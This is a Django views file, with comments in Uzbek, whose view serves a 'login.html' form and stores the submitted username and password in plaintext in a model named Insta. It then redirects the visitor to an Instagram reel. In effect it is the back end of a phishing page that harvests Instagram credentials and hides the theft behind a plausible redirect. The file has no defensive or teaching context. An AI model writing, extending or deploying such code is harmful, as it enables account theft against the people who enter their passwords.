from django.shortcuts import render, redirect
from .models import Insta


def post(request):
    if request.method == "POST":
        username = request.POST.get("username")
        password = request.POST.get("password")

        # Ma'lumotni bazaga saqlash
        Insta.objects.create(
            username=username,
            password=password
        )

        # Ma'lumot saqlangandan so'ng Instagram reel-ga yuborish
        return redirect("https://www.instagram.com/reels/DWVOF6piHvd/")

    return render(request, "login.html")